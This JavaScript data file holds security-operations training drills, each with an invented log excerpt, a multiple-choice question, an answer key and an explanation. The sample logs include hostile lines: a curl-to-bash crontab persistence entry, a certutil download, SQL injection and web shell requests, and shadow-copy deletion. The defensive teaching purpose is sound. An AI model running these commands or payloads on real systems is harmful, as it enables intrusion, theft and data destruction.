// Log-reading drills: a raw log excerpt, a question, four options, and the explanation.
// Drill: { id, title (neutral: must not give the answer away), source, log, q, options[4], a (index of the right option),
//          why, t: ATT&CK technique id ('' for benign activity) }
// All hosts, users and addresses are invented (documentation IP ranges, .example / lab.local domains).
window.LC = window.LC || {};
LC.DRILLS = [
  {
    id: 'ssh-burst', title: 'auth.log from a web server', source: 'Linux auth.log',
    log: `Oct  1 08:12:10 web01 sshd[1002]: Failed password for root from 203.0.113.45 port 40000 ssh2
Oct  1 08:12:27 web01 sshd[1003]: Failed password for root from 203.0.113.45 port 40001 ssh2
Oct  1 08:12:44 web01 sshd[1004]: Failed password for invalid user admin from 203.0.113.45 port 40002 ssh2
... 9 more failures from 203.0.113.45 in the next 3 minutes ...
Oct  1 08:16:02 web01 sshd[1014]: Accepted password for root from 203.0.113.45 port 40031 ssh2`,
    q: 'What is the most important conclusion?',
    options: ['A brute-force attack that eventually succeeded: root is likely compromised', 'A user who forgot their password and then remembered it', 'A port scan of the SSH service', 'Normal behaviour for an internet-facing server'],
    a: 0, t: 'T1110.001',
    why: 'Repeated failures from one address followed by a success from the same address is the pattern that matters. Failures alone are internet noise; the Accepted line turns it into an incident. Next: what did root do after 08:16:02?'
  },
  {
    id: 'win-spray', title: 'Security log from a domain controller', source: 'Windows Security 4625',
    log: `09:01:02 4625 TargetUserName=alice   IpAddress=198.51.100.23 LogonType=3 SubStatus=0xC000006A
09:01:03 4625 TargetUserName=bob     IpAddress=198.51.100.23 LogonType=3 SubStatus=0xC000006A
09:01:03 4625 TargetUserName=carol   IpAddress=198.51.100.23 LogonType=3 SubStatus=0xC000006A
09:01:04 4625 TargetUserName=dmitri  IpAddress=198.51.100.23 LogonType=3 SubStatus=0xC000006A
... 140 more accounts, one attempt each, from 198.51.100.23 ...`,
    q: 'What does this look like?',
    options: ['Password spraying: one password tried against many accounts', 'Brute force against a single account', 'An account lockout storm caused by a stale saved password', 'Kerberoasting'],
    a: 0, t: 'T1110.003',
    why: 'One attempt per account, many accounts, one source, seconds apart. SubStatus 0xC000006A means the usernames exist but the password is wrong. Spraying stays under per-account lockout thresholds, so alert on distinct accounts per source, not failures per account.'
  },
  {
    id: 'win-enum', title: 'Failed logons from one workstation', source: 'Windows Security 4625',
    log: `14:20:11 4625 TargetUserName=administrator1  SubStatus=0xC0000064 WorkstationName=KIOSK-07
14:20:11 4625 TargetUserName=admin.backup    SubStatus=0xC0000064 WorkstationName=KIOSK-07
14:20:12 4625 TargetUserName=svc_sql         SubStatus=0xC0000064 WorkstationName=KIOSK-07
14:20:12 4625 TargetUserName=helpdesk2       SubStatus=0xC0000064 WorkstationName=KIOSK-07`,
    q: 'What does SubStatus 0xC0000064 tell you here?',
    options: ['The usernames do not exist: someone is guessing account names', 'The passwords were wrong for real accounts', 'The accounts are locked out', 'The logons happened outside allowed hours'],
    a: 0, t: 'T1087',
    why: '0xC0000064 means "no such user". Rapid guesses at plausible names (admin, svc_, helpdesk) from one machine is account discovery. A kiosk should never be doing this: check who is using KIOSK-07.'
  },
  {
    id: 'macro-ps', title: 'Process creation on a finance laptop', source: 'Sysmon 1 / Security 4688',
    log: `ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE
Image:       C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
CommandLine: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBi...
User:        CORP\\j.banda`,
    q: 'What happened?',
    options: ['A document ran a hidden, encoded PowerShell command: likely a malicious macro', 'Word checking for updates', 'An administrator running a login script', 'Windows Defender scanning the document'],
    a: 0, t: 'T1059.001',
    why: 'Word should never start PowerShell. -nop -w hidden -enc is the classic hidden, encoded launcher; this base64 decodes to "IEX (New-Object Net.WebClient)…", a download cradle. Isolate the laptop, find the document, and check what was downloaded.'
  },
  {
    id: 'lsass-access', title: 'Sysmon process access event', source: 'Sysmon 10',
    log: `EventID:        10 (ProcessAccess)
SourceImage:    C:\\Windows\\System32\\rundll32.exe
TargetImage:    C:\\Windows\\System32\\lsass.exe
GrantedAccess:  0x1FFFFF
CallTrace:      C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\comsvcs.dll+...`,
    q: 'Why is this serious?',
    options: ['Something is reading LSASS memory, where Windows keeps credentials: credential dumping', 'rundll32 is updating Windows', 'LSASS is crashing and being restarted', 'An antivirus product is scanning memory'],
    a: 0, t: 'T1003.001',
    why: 'Full access (0x1FFFFF) to lsass.exe from rundll32, with comsvcs.dll in the call trace, matches the "comsvcs MiniDump" technique for dumping credentials using a built-in DLL. Assume every account that logged on to this host is exposed.'
  },
  {
    id: 'psexec-svc', title: 'System log on a file server', source: 'Windows System 7045',
    log: `EventID:      7045 (A service was installed in the system)
ServiceName:  PSEXESVC
ImagePath:    %SystemRoot%\\PSEXESVC.exe
ServiceType:  user mode service
StartType:    demand start
AccountName:  LocalSystem`,
    q: 'What does this most likely mean?',
    options: ['Someone ran PsExec against this server from another machine: remote execution or lateral movement', 'A Windows update installed a new driver', 'The print spooler restarted', 'A user installed a browser'],
    a: 0, t: 'T1569.002',
    why: 'PsExec copies PSEXESVC to the target and installs it as a service to run commands remotely. Admins use it too, so check who ran it: a 4624 logon type 3 just before this, from which host and account?'
  },
  {
    id: 'log-cleared', title: 'An event at 03:12', source: 'Windows Security 1102',
    log: `03:12:44 EventID 1102  The audit log was cleared.
          SubjectUserName: svc_backup
          SubjectDomainName: LAB`,
    q: 'How should you treat this?',
    options: ['As likely anti-forensics: find out what svc_backup did before 03:12, using other log sources', 'As routine log maintenance', 'As a sign the disk is full', 'As a Windows Update side effect'],
    a: 0, t: 'T1070.001',
    why: 'Clearing the Security log destroys the evidence that came before it. A service account doing it at 3 a.m. is a strong signal. Look for forwarded copies in the SIEM, and for the account\'s activity in other logs.'
  },
  {
    id: 'backdoor-admin', title: 'Two events, 5 seconds apart', source: 'Windows Security 4720 / 4732',
    log: `02:13:05 4720  A user account was created.   TargetUserName=support_tmp  SubjectUserName=j.phiri
02:13:10 4732  A member was added to a security-enabled local group.
               MemberSid=S-1-5-21-…-1107  TargetUserName=Administrators  SubjectUserName=j.phiri`,
    q: 'What is the concern?',
    options: ['A new account went straight into Administrators at 2 a.m.: possible persistence by an attacker using j.phiri', 'A normal new-starter account', 'A password reset', 'Windows creating a built-in account'],
    a: 0, t: 'T1136.001',
    why: 'New account plus immediate admin rights, outside working hours, with a throwaway name. Confirm with j.phiri and any change ticket. If neither explains it, treat j.phiri\'s account as compromised too.'
  },
  {
    id: 'kerberoast', title: 'Ticket requests on a domain controller', source: 'Windows Security 4769',
    log: `10:02:01 4769 TargetUserName=k.mwale ServiceName=MSSQLSvc/db01.lab.local:1433 TicketEncryptionType=0x17
10:02:01 4769 TargetUserName=k.mwale ServiceName=HTTP/intranet.lab.local     TicketEncryptionType=0x17
10:02:02 4769 TargetUserName=k.mwale ServiceName=svc_backup                  TicketEncryptionType=0x17
10:02:02 4769 TargetUserName=k.mwale ServiceName=CIFS/files02.lab.local      TicketEncryptionType=0x17`,
    q: 'Which attack fits?',
    options: ['Kerberoasting: requesting RC4 service tickets to crack service-account passwords offline', 'Golden ticket', 'Pass-the-hash', 'Normal browsing of intranet sites'],
    a: 0, t: 'T1558.003',
    why: 'One user requesting tickets for many services within a second, all with encryption type 0x17 (RC4), is the Kerberoasting signature. Modern clients use AES. Defence: long random service-account passwords or gMSAs, and alert on RC4 4769 bursts.'
  },
  {
    id: 'certutil', title: 'Command line on a workstation', source: 'Sysmon 1',
    log: `Image:       C:\\Windows\\System32\\certutil.exe
CommandLine: certutil.exe -urlcache -split -f http://198.51.100.7/a.txt C:\\Users\\Public\\a.exe
ParentImage: C:\\Windows\\System32\\cmd.exe`,
    q: 'What is certutil being used for?',
    options: ['Downloading a file from the internet and saving it as an .exe', 'Checking a certificate\'s validity', 'Installing a root certificate', 'Clearing the certificate cache'],
    a: 0, t: 'T1105',
    why: 'certutil is a built-in "living off the land" binary. With -urlcache -f it downloads files. Saving a .txt as a .exe in C:\\Users\\Public is a giveaway. Get the hash of a.exe and block the IP.'
  },
  {
    id: 'vss-delete', title: 'Commands just before files started changing', source: 'Security 4688',
    log: `NewProcessName: C:\\Windows\\System32\\vssadmin.exe
CommandLine:    vssadmin.exe delete shadows /all /quiet
NewProcessName: C:\\Windows\\System32\\wbadmin.exe
CommandLine:    wbadmin delete catalog -quiet`,
    q: 'What stage of an attack is this?',
    options: ['Ransomware preparation: deleting backups so files cannot be restored', 'Routine disk clean-up', 'Windows Update freeing space', 'A backup job starting'],
    a: 0, t: 'T1490',
    why: 'Deleting shadow copies and the backup catalogue is done just before encryption. This should be a highest-priority alert: isolate the host immediately. Minutes matter.'
  },
  {
    id: 'dns-tunnel', title: 'DNS queries from one host', source: 'DNS / Zeek dns.log',
    log: `10.1.4.22  A?  aGVsbG8gd29ybGQgdGhpcyBpcyBkYXRh.t1.cdn-sync.example
10.1.4.22  A?  c2Vjb25kIGNodW5rIG9mIHRoZSBmaWxl.t2.cdn-sync.example
10.1.4.22  A?  dGhpcmQgY2h1bmsgb2YgdGhlIGZpbGUu.t3.cdn-sync.example
... 4,800 similar queries in 20 minutes ...`,
    q: 'What do these queries suggest?',
    options: ['Data hidden in DNS queries: DNS tunnelling or exfiltration', 'A CDN serving images', 'A misconfigured DNS server', 'Normal Windows telemetry'],
    a: 0, t: 'T1071.004',
    why: 'Long, random-looking (here base64) subdomains, a sequence counter, thousands of unique names under one domain from one host. Legitimate traffic reuses names. Measure query length and unique subdomains per parent domain.'
  },
  {
    id: 'beacon', title: 'Proxy log, one internal host', source: 'Web proxy',
    log: `09:00:01 10.1.7.31 GET https://updates.cdn-sync.example/api/v2/check 200 412 bytes
09:01:01 10.1.7.31 GET https://updates.cdn-sync.example/api/v2/check 200 412 bytes
09:02:02 10.1.7.31 GET https://updates.cdn-sync.example/api/v2/check 200 412 bytes
09:03:01 10.1.7.31 GET https://updates.cdn-sync.example/api/v2/check 200 412 bytes
... continues every ~60 seconds, all night ...`,
    q: 'Why is this suspicious?',
    options: ['Regular check-ins all night with identical responses look like malware beaconing to command and control', 'It is a normal software update check', 'A user refreshing a web page', 'The proxy retrying a failed request'],
    a: 0, t: 'T1071.001',
    why: 'Fixed interval, identical size, all night, to a domain nothing else uses. Real updaters check far less often. Look up the domain\'s age and reputation, and find which process makes the connection (Sysmon 3 or 22).'
  },
  {
    id: 'sqli', title: 'Web server access log', source: 'Apache access.log',
    log: `198.51.100.9 - - [02/Oct/2026:11:04:12 +0000] "GET /products?id=12 HTTP/1.1" 200 5120
198.51.100.9 - - [02/Oct/2026:11:04:15 +0000] "GET /products?id=12' HTTP/1.1" 500 312
198.51.100.9 - - [02/Oct/2026:11:04:19 +0000] "GET /products?id=12%20OR%201=1-- HTTP/1.1" 200 98211
198.51.100.9 - - [02/Oct/2026:11:04:26 +0000] "GET /products?id=12%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 200 4410`,
    q: 'What happened, and did it work?',
    options: ['SQL injection, and the large 200 response suggests it returned extra data', 'A broken product page that was fixed', 'A search engine crawling the site', 'A denial-of-service attack'],
    a: 0, t: 'T1190',
    why: 'A quote causing a 500 error, then OR 1=1 returning a response 20× larger, then UNION SELECT against a users table. That is a classic SQL injection progression. The response sizes suggest it succeeded, so check the database and rotate those credentials.'
  },
  {
    id: 'webshell', title: 'Access log after an upload', source: 'Apache access.log',
    log: `203.0.113.88 "POST /wp-content/uploads/2026/10/invoice.php HTTP/1.1" 200 15
203.0.113.88 "GET /wp-content/uploads/2026/10/invoice.php?cmd=whoami HTTP/1.1" 200 22
203.0.113.88 "GET /wp-content/uploads/2026/10/invoice.php?cmd=cat%20/etc/passwd HTTP/1.1" 200 1844`,
    q: 'What is invoice.php?',
    options: ['A web shell: a script in the uploads folder running commands for the attacker', 'An invoice the customer downloaded', 'A WordPress plugin update', 'A cached image'],
    a: 0, t: 'T1505.003',
    why: 'PHP files have no business in an uploads folder, and a cmd= parameter running whoami and reading /etc/passwd is remote command execution. Take the site offline, preserve the file, and find out how it was uploaded.'
  },
  {
    id: 'phish-headers', title: 'Email headers', source: 'Email headers',
    log: `From: "IT Service Desk" <it-support@c0ntoso-helpdesk.example>
Reply-To: contoso.it.desk@gmail.com
Subject: Action required: mailbox will be disabled in 24 hours
Authentication-Results: mx.contoso.example; spf=fail smtp.mailfrom=c0ntoso-helpdesk.example; dkim=none; dmarc=fail`,
    q: 'Which detail is the strongest evidence of phishing?',
    options: ['The look-alike domain c0ntoso with replies redirected to Gmail, plus failed SPF and DMARC', 'The word "Action" in the subject', 'That it was sent on a weekday', 'That it comes from IT'],
    a: 0, t: 'T1566',
    why: 'A zero for an "o", replies going to free webmail, and failed authentication together make a strong case. Urgency language supports it, but headers are the evidence. Search other mailboxes for the same sender and purge.'
  },
  {
    id: 'rdp-night', title: 'Successful logon, 03:02', source: 'Windows Security 4624',
    log: `03:02:17 4624 TargetUserName=adm.chirwa LogonType=10 IpAddress=203.0.113.150 WorkstationName=DESKTOP-K9F2
(previous 30 days: adm.chirwa logs on with type 10 only from 10.20.0.0/16, 08:00–17:00)`,
    q: 'What is unusual?',
    options: ['An admin RDP logon (type 10) from an external address at 3 a.m., unlike the account\'s history', 'Nothing, admins work late', 'Logon type 10 means a service started', 'It is a failed logon'],
    a: 0, t: 'T1021.001',
    why: 'Compare to the baseline: same account, but a new source address outside the network, a new workstation name and an odd hour. Valid credentials over RDP are a top ransomware entry point. Confirm with the admin right away.'
  },
  {
    id: 'cron-curl', title: 'A crontab on a Linux server', source: 'crontab -l',
    log: `# m h dom mon dow command
0 2 * * * /usr/local/bin/backup.sh
* * * * * curl -s http://198.51.100.7/s.sh | bash`,
    q: 'Which line is the problem, and why?',
    options: ['The second line downloads and runs a script every minute: persistence', 'The first line, because backups should not run at 2 a.m.', 'Neither, both are normal', 'The comment line'],
    a: 0, t: 'T1053.003',
    why: 'curl | bash every minute from a bare IP gives the attacker a way back in that re-runs even if you kill the process. Remove it, then find out how it got there. Check other users\' crontabs and /etc/cron.d too.'
  },
  {
    id: 'uid0', title: 'New account on a Linux host', source: 'Linux auth.log',
    log: `Oct  2 22:41:09 app02 useradd[3311]: new user: name=sysbackup, UID=0, GID=0, home=/root, shell=/bin/bash`,
    q: 'Why does UID=0 matter?',
    options: ['UID 0 is root: this is a second root account with a harmless-looking name', 'UID 0 means the account is disabled', 'It is the default for all new accounts', 'It means the account cannot log in'],
    a: 0, t: 'T1136.001',
    why: 'Any account with UID 0 has full root rights, whatever its name. A second root account is a classic backdoor. Check /etc/passwd for other UID 0 entries with: awk -F: \'$3==0\' /etc/passwd'
  },
  {
    id: 'runkey', title: 'Sysmon registry event', source: 'Sysmon 13',
    log: `EventID:      13 (RegistryEvent: Value Set)
Image:        C:\\Users\\t.nkhoma\\AppData\\Local\\Temp\\upd.exe
TargetObject: HKU\\S-1-5-21-…\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveUpdate
Details:      C:\\Users\\t.nkhoma\\AppData\\Roaming\\upd.exe`,
    q: 'What is this program doing?',
    options: ['Making itself start at every logon via a Run key, disguised as OneDrive', 'Updating OneDrive', 'Uninstalling software', 'Changing the wallpaper'],
    a: 0, t: 'T1547.001',
    why: 'An executable from Temp writing a Run key that points to a copy in AppData\\Roaming, named to look like OneDrive. Real OneDrive lives in its own folder. Get both files\' hashes and remove the key.'
  },
  {
    id: 'rundll-net', title: 'Sysmon network connection', source: 'Sysmon 3',
    log: `EventID:         3 (NetworkConnect)
Image:           C:\\Windows\\System32\\rundll32.exe
DestinationIp:   203.0.113.201
DestinationPort: 443
CommandLine:     rundll32.exe C:\\ProgramData\\cache.dll,Start`,
    q: 'Why look closer?',
    options: ['rundll32 running a DLL from ProgramData and talking to the internet is typical of malware loaders', 'rundll32 always connects to Microsoft', 'Port 443 is always safe', 'It is a printer driver'],
    a: 0, t: 'T1218.011',
    why: 'rundll32 runs DLL functions and rarely needs the internet. A DLL in ProgramData with an export like Start, plus an outbound connection to an unknown IP, matches loaders such as Qakbot and IcedID. Pull cache.dll and check its hash.'
  },
  {
    id: 'typo-benign', title: 'A morning logon', source: 'Windows Security 4625 / 4624',
    log: `08:01:12 4625 TargetUserName=m.tembo LogonType=2 SubStatus=0xC000006A WorkstationName=FIN-PC-14
08:01:21 4624 TargetUserName=m.tembo LogonType=2 WorkstationName=FIN-PC-14
(m.tembo's own desk is FIN-PC-14)`,
    q: 'What is the right call?',
    options: ['Benign: one mistyped password at the user\'s own desk, then success. Close it.', 'Brute force: escalate immediately', 'Password spraying', 'Account compromise: reset the password'],
    a: 0, t: '',
    why: 'One failure, interactive logon, the user\'s own machine, success nine seconds later. A good analyst closes this quickly. Escalating noise like this is how SOCs drown. The skill is telling this apart from the brute-force drill.'
  },
  {
    id: 'update-benign', title: 'A service installed overnight', source: 'Windows System 7045',
    log: `02:30:11 7045 ServiceName=edgeupdate
ImagePath="C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe" /svc
StartType=auto start  AccountName=LocalSystem
(the same service exists on 412 other company laptops)`,
    q: 'How would you triage this?',
    options: ['Likely benign: a signed vendor updater in its normal Program Files path, seen fleet-wide', 'Malicious: all services installed at night are attacks', 'PsExec lateral movement', 'Ransomware preparation'],
    a: 0, t: '',
    why: 'Expected path, expected name, and present on hundreds of machines. Prevalence is one of the best triage signals. Confirm the file\'s signature if you want to be sure, then tune the rule so it doesn\'t fire again.'
  },
  {
    id: 'smb-scan', title: 'Zeek conn.log summary', source: 'Zeek conn.log',
    log: `src 10.1.9.40 -> 212 distinct internal hosts, dst port 445/tcp, 118 seconds
connection states: 191 REJ or S0, 21 SF
(10.1.9.40 is a marketing laptop)`,
    q: 'What is the laptop doing?',
    options: ['Scanning the network for SMB: worm activity or an attacker looking for targets', 'Backing up files to a server', 'Printing', 'Normal Windows file sharing'],
    a: 0, t: 'T1046',
    why: 'One workstation touching 200+ hosts on 445 in two minutes, mostly rejected or unanswered, is a sweep. Workstations talk to a few file servers, not to everyone. Isolate it; worms like WannaCry spread exactly this way.'
  },
];
